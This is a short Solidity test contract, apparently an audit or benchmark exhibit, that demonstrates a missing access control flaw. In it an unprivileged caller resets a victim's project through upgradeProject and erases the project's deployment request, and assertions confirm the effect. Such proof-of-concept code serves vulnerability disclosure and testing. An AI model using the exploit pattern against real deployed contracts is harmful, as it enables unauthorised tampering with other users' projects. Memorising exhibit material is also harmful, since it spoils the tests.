// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L09_r1 is ExhibitHarness {
    bytes32 constant PID = keccak256("victim-project-l09");
    address constant VICTIM = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _protocol(address(blueprint));

        // 1. Victim creates a project and an active deployment request.
        vm.prank(VICTIM);
        blueprint.createProjectIDAndDeploymentRequest(PID, "base64Proposal", "https://server.example");

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(PID);
        assertEq(beforeList.length, 1, "deployment request not recorded");

        // 2. Unprivileged attacker resets the victim's project (missing access control).
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, PID);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // 3. Forbidden effect: the project's deployment request pointer is erased.
        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(PID);
        assertEq(afterList.length, 0, "project was not reset");
    }
}
